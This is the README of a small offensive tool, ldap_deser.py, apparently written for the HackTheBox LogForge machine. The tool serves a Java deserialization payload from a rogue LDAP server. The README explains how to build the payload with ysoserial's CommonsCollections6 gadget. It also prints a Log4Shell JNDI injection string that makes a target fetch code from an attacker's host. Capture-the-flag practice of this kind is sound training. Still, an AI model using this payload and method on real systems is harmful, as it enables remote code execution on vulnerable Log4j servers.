# ldap_deser.py
Small Python LDAP server that serves a Java deserialization payload. Used for HTB:LogForge Machine since I couldn't get it working with CC5 or JNDI-Exploit-Kit.

##Usage: 

```
python3 ldap_deser.py <port> <payload.ser>
```

Generate the '.ser' payload with ysoserial(e.g. I used CommonsCollections6 since CommonsCollections5 didn't work on my machine), the run the command with you '.ser' file.

Inject via Log4Shell on target:

```
${jndi:ldap://<YOUR_IP>:<port>/anything}
